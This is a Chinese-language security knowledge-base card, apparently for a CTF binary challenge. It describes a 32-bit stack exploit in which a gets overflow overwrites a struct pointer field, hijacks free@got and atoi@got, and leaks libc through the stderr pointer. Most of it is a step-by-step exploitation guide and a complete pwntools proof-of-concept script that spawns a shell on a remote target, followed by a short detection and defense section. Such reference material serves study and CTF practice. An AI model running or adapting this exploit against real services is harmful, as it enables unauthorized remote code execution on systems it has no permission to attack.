---
id: binary-pwn-stack-gets-pointer-field-arbitrary-write-got-hijack
title: gets 溢出覆盖数字结构体的指针字段转任意地址写：改 free@got 为 main 重入、借 stderr 全局指针泄 libc，再把 atoi@got 写成 system
type: scenario
domain: binary
path: binary/pwn/stack
technique: gets-pointer-field-overwrite-arbitrary-write-got-hijack
tags:
- pwn
- stack
- gets
- arbitrary-write
- got-hijack
- struct-overflow
- partial-relro
- i386
- libc-leak
- ret2system
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:39+08:00'
  notes: 已对照原文利用脚本核对：gets 覆写 ptr→任意写、free@got=main(0x80489C9) 重入、stderr-4/stderr 泄露 libc（+0x100000000-0x1b2cc0）、atoi@got=system 后 /bin/sh 均一致；卡中 main 十进制示例已由错误的 134549961 订正为 134515145（0x80489C9）；dedup 判 new，与堆指针覆写等候选非同链；未设 affected_versions；未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-gets-pointer-field-arbitrary-write-got-hijack/
draft: false
kb_aliases:
- gets 覆盖 ptr 任意写
- 排序题结构体指针覆写 GOT
- free@got 改 main 重入
- stderr 泄 libc 32 位负数补码
- atoi@got 改 system
- 32 位 gets 任意写 GOT 劫持
---

## 一句话结论

一道 32 位排序题把输入的数字存进“16 字节字符串 + 若干整数/指针字段”的结构体，并用无长度限制的 `gets` 读入，溢出可以覆写排在其后的指针字段 `ptr`：排序/输出过程经 `ptr` 写数字时就成了任意 4 字节写——先把 `str(main_addr)` 写进 `free@got` 让程序可重复进入，再把 `ptr` 指到 `stderr` 等 libc 全局指针变量处以整数输出泄露 `libc_base`，最后把 `str(system)` 写进 `atoi@got`，再输入 `/bin/sh` 让 `atoi("/bin/sh")` 变成 `system("/bin/sh")` 拿 shell。

## 原理

- **有漏洞的读取**：程序询问 `how many numbers do you want to sort?`，再逐个用 `gets` 读 `the Nth number:` 到结构体的 16 字节字符数组；`gets` 不检查长度，多写的内容会溢出到同一结构体后续字段，直到下一个结构体/指针。
- **结构体布局与指针字段**（由原文 payload 反推）：每个元素大致是
  `char buf[16]; int a; int b; int c; void *ptr;`
  攻击者控制的 16 字节数字串之后，依次可写 `p32(a)+p32(b)+p32(c)+p32(ptr)`。程序在排序/处理时会把数字结果经 `ptr` 读写：`ptr` 可控 => 写到任意地址的 4 字节写原语（原文：`gets覆盖ptr，导致任意写`）。
- **第一步：把一次性利用变成循环**——`free@got = main`。第一个数用 `str(main_addr)`（十进制字符串，如 `134515145`，`atoi` 后即 `0x80489c9`），`ptr=p32(got_free)`；程序把该数字写到 `free@got`。随后程序调用 `free` 时跳到 `main`，重新开始菜单，于是可以再来多次。
- **第二步：泄露 libc**——32 位 ELF 的 `stderr`/`stdout` 等 libc 全局变量常以 COPY relocation 放在可执行文件的 `.bss`（原文 `stderr = 0x804a060`），其值是 libc 里的 `FILE*` 指针。构造两个数：一个填 `stderr-4`、一个填 `stderr` 作为 `ptr`，程序读出/输出该处整数时就会把 libc 地址的低 32 位打印出来；输出是按有符号十进制整数格式，收到负数时补 `0x100000000`，再减去本 libc 中该符号偏移（原文 `0x1b2cc0`）得到 `libc_base = int(leak) + 0x100000000 - 0x1b2cc0`。
- **第三步：`atoi@got = system`**——用同样的写下原语，`buf=str(system_addr)`、`ptr=atoi@got` 写入。之后程序再次询问要排序的数字时，输入字符串 `/bin/sh`，程序内部 `atoi("/bin/sh")` 实际调用 `system("/bin/sh")`，拿 shell。
- **为什么可行**：32 位非 PIE 程序地址固定（`0x8048000` 段）、GOT 可写（Partial RELRO 或以下）、有对应 libc 文件用于计算 `system` 和 `stderr/...` 偏移；`gets` 读入不受限。

## 触发条件

- 32 位（i386）ELF 网络服务，未开 PIE（GOT/代码地址固定）且 GOT 可写（无 Full RELRO）。
- 用 `gets`（或其它无界读）把用户输入读进一个 16 字节左右的结构体字段，其后紧邻其它字段，其中有会被程序用于读写数据的指针字段。
- 排序/结果输出流程会通过该指针读写 4 字节整数，且可控制“要排序的数字”内容（`atoi` 的输入）与数量。
- 提供与远程相同的 libc 文件（或可由泄露值识别版本）。

## 利用步骤

1. 逆向后确认结构体各字段：16 字节数字串，后跟 `p32(a)+p32(b)+p32(c)+p32(ptr)`；确认排序/结果流程通过 `ptr` 写/读（例如 `*ptr = atoi(buf)` 或排序时读写）。
2. 第一轮：`how many numbers` 回答 `1`，第 1 个数发送
   `str(main_addr).ljust(16,"\x00") + p32(1) + p32(0)*2 + p32(got_free)`
   使 `free@got = main`；之后触发 `free`（程序退出/释放时的 free）就会重新进 `main`。
3. 第二轮（泄露）：`how many numbers` 回答 `2`；第 1 个数为 `"-"+str(0x7fffffff).ljust(16,"\x00") + p32(2)+p32(0)*2+p32(stderr-4)`，第 2 个数为 `"0".ljust(16,"\x00") + p32(2)+p32(11)*2+p32(stderr)`（后两个整数是原文 payload 里的可控字段值）。读 `Here is the result:\n` 之后的整数：
   `libc_base = int(p.recvuntil(" ",drop=True)) + 0x100000000 - 0x1b2cc0`
   （若泄露为负数，加 `0x100000000` 还原无符号低 32 位；`0x1b2cc0` 为该 libc 对应符号的偏移，按目标 libc 替换）。
4. 第三轮：写 `atoi@got = system`：`str(system_addr + libc_base - 0x100000000).ljust(16,"\x00") + p32(1)+p32(0)*2+p32(got_atoi)`；随后进入下一次排序输入时发送 `/bin/sh`，程序调用 `atoi("/bin/sh")` 即 `system("/bin/sh")`。
5. 交互拿 shell / 读 flag。

## PoC

```python
from pwn import *
# 32 位：p = remote(host, port); elf = ELF('./quicksort'); libc = ELF('./libc.so.6')
got_free = 0x804a018          # free@got
main_addr = 0x80489C9         # main
stderr = 0x804a060            # 可执行文件 .bss 中的 stderr 全局指针（COPY reloc）

def leak_libc(p):
    # 1) free@got = main：把 main 的十进制当“数字”写进去，之后 free() 回到 main
    payload = str(main_addr).ljust(16, "\x00")
    payload += p32(1) + p32(0) * 2 + p32(got_free)
    p.recvuntil("how many numbers do you want to sort?")
    p.sendline("1")
    p.recvuntil("the 1th number:")
    p.sendline(payload)

    # 2) 把 ptr 指向 stderr-4 / stderr，排序输出时读出 libc 指针
    p.recvuntil("how many numbers do you want to sort?")
    p.sendline("2")
    p.recvuntil("the 1th number:")
    payload = ("-" + str(0x7fffffff)).ljust(16, "\x00")
    payload += p32(2) + p32(0) * 2 + p32(stderr - 4)
    p.sendline(payload)
    p.recvuntil("the 2th number:")
    payload = "0".ljust(16, "\x00")
    payload += p32(2) + p32(11) * 2 + p32(stderr)
    p.sendline(payload)
    p.recvuntil("Here is the result:\n")
    leak = int(p.recvuntil(" ", drop=True))
    return leak + 0x100000000 - 0x1b2cc0

def get_shell(p, libc_base):
    # 3) atoi@got = system，随后 atoi("/bin/sh") -> system("/bin/sh")
    p.recvuntil("how many numbers do you want to sort?")
    p.sendline("1")
    p.recvuntil("the 1th number:")
    payload = str(libc.symbols["system"] + libc_base - 0x100000000)
    payload = payload.ljust(16, "\x00")
    payload += p32(1) + p32(0) * 2 + p32(elf.got["atoi"])
    p.sendline(payload)

    p.recvuntil("how many numbers do you want to sort?")
    p.sendline("1")
    p.recvuntil("the 1th number:")
    p.sendline("/bin/sh")
    p.interactive()

if __name__ == "__main__":
    p = remote("target", 10000)
    libc_base = leak_libc(p)
    log.info("libc_base = %#x", libc_base)
    get_shell(p, libc_base)
```

注：PoC 按原文脚本整理；字段值 `p32(1)/p32(2)`、`0/11` 及偏移 `0x1b2cc0` 为原文环境（32 位 libc）取值，复用需按目标二进制/ libc 调整；未在本机复跑。

## 变体与关联

- 变体：不一定要把 `free@got` 改成 `main`，改成任意“重入菜单”的函数或 puts 等都能把一次性写变多次；泄漏也可用其它可读 GOT/全局指针（stdout、stdin、`__libc_start_main` 等）。
- 关联（指针字段覆写转任意写）：[[binary-pwn-heap-pointer-field-overwrite-arbitrary-write-got]]（堆版 `strcpy` 覆写 `i2->name` 指向 printf@GOT）、[[binary-pwn-stack-sscanf-int-controlled-pointer-arbitrary-write]]（栈溢出改 sscanf 指针参数）、[[binary-pwn-stack-stack-chk-fail-got-reenter-vuln-ret-second-overflow-jmp-rsp]]（GOT 改为重入函数）。
- 关联（GOT 劫持与 libc 泄露）：[[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]、[[binary-pwn-format-string-got-hijack]]、[[binary-pwn-rop-x64-csu-hidden-pop-rdi-rsi-gadgets]]。
- 边界：Full RELRO（GOT 只读）时写 GOT 不可行，需改走 `__free_hook`/`__malloc_hook` 或 FSOP；程序若检查结构体字段合法性（数量、索引必须匹配数组）则伪造字段会被拒绝；PIE 下需先泄露代码基址；没有 libc 文件时只能泄露后匹配版本。

## 检测与防御

- 检测：代码审计优先把 `gets` 换成 `fgets(buf, sizeof buf, stdin)`，对结构体字段长度/数量/索引做校验；二进制可开 `-fstack-protector`/PIE/Full RELRO，编译加 `-D_FORTIFY_SOURCE=2`；运行时看到含有大量 `\x00` 与非打印字节的输入、单连接内多次“排序数字”请求（重入特征）时告警。
- 防御：任何用户输入禁止用无长度限制的 `gets`（删除/替换）；输出结构体内指针不得由用户输入直接参与读写；GOT 全只读（`-Wl,-z,relro,-z,now`）；开启 PIE/ASLR；上线前用 checksec 检查。
